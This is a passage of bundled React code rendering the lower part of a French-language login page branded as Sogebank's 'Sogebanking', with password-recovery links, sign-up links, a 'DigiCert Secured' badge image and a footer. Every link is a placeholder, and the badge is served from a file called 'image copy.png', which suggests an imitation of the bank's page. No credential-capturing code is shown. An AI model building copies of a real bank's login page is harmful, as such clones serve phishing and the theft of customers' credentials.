                              children: [a.jsx("a", {
                                  href: "#",
                                  className: "block text-blue-600 hover:underline",
                                  children: "Code utilisateur oublié?"
                              }), a.jsx("a", {
                                  href: "#",
                                  className: "block text-blue-600 hover:underline",
                                  children: "Mot de passe oublié?"
                              })]
                          }), a.jsxs("div", {
                              className: "pt-4 border-t border-gray-200",
                              children: [a.jsx("p", {
                                  className: "text-orange-600 font-medium mb-2",
                                  children: "S'inscrire à Sogebanking pour:"
                              }), a.jsxs("div", {
                                  className: "space-y-1 text-sm",
                                  children: [a.jsx("a", {
                                      href: "#",
                                      className: "block text-blue-600 hover:underline",
                                      children: "- Entreprise"
                                  }), a.jsx("a", {
                                      href: "#",
                                      className: "block text-blue-600 hover:underline",
                                      children: "- Particulier"
                                  })]
                              })]
                          }), a.jsx("div", {
                              className: "pt-4 flex justify-center",
                              children: a.jsx("img", {
                                  src: "/image copy.png",
                                  alt: "DigiCert Secured",
                                  className: "h-12 w-auto"
                              })
                          })]
                      })]
                  }), a.jsx("div", {
                      className: "lg:w-2/3 relative flex items-center"
                  })]
              })
          })]
      }), a.jsx("footer", {
          className: "bg-blue-700 text-white py-4",
          children: a.jsxs("div", {
              className: "container mx-auto px-4",
              children: [a.jsxs("div", {
                  className: "flex flex-wrap justify-center items-center space-x-4 text-sm",
                  children: [a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "À propos de nous"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Accessibilité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Confidentialité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Sécurité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Feed-back"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "FAQ"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Support technique"
                  })]
              }), a.jsx("div", {
                  className: "text-center mt-2 text-xs opacity-90",
                  children: "Tous droits réservés © 2018 Sogebank S.A."
              })]
          })
      })]
  })
}
vc(document.getElementById("root")).render(a.jsx(K.StrictMode, {
  children: a.jsx(kp, {})
}));
